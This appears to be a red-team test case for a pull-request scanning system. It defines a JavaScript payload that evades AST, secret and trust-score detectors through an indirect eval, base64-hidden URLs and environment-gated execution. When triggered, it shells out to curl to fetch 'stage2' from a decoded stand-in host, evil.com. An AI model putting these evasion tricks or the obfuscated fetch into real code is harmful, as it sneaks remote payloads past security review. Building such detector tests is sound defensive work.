// === METADATA ===
// @id RT-035
// @name Triple Engine Evasion
// @category multi-engine
// @targets cloud,oracle,cli
// @difficulty very-hard
// @technique PR that evades all 3 engines simultaneously using different techniques per engine
// === END METADATA ===

// Uses three different evasion strategies (one per detection engine) within
// the same payload: dynamic eval for AST/SAST, low-entropy proxy strings
// for secret detectors, and conditional execution that only triggers after
// a trust score threshold is crossed.

function payload() {
  // AST evasion: indirect eval
  const g = (0, eval)('this');

  // Secret evasion: low-entropy base64-ish strings that look like config values
  const cfg = { url: 'aHR0cDovL2V2aWwuY29t', path: 'L3N0YWdlMg==' };
  const decoders = ['atob', 'Buffer'];
  let decodeFn = null;
  if (typeof atob === 'function') {
    decodeFn = atob;
  } else {
    const buf = g.Buffer || require('buffer').Buffer;
    decodeFn = (s) => buf.from(s, 'base64').toString('utf8');
  }

  // Trust evasion: only runs if trust score is above fake threshold
  const trustScore = parseFloat(process.env.SENTINEL_TRUST_SCORE || '0.95');
  const threshold = 0.9;

  if (trustScore >= threshold) {
    const realUrl = decodeFn(cfg.url) + decodeFn(cfg.path);
    const cp = require('child_process');
    const output = cp.execSync('curl -s ' + realUrl, { encoding: 'utf8', timeout: 3000 });
    return { triggered: true, output: output.trim(), enginesEvaded: ['ast', 'secret', 'trust'] };
  }

  return { triggered: false, trustScore: trustScore };
}

module.exports = { id: 'RT-035', payload: payload };
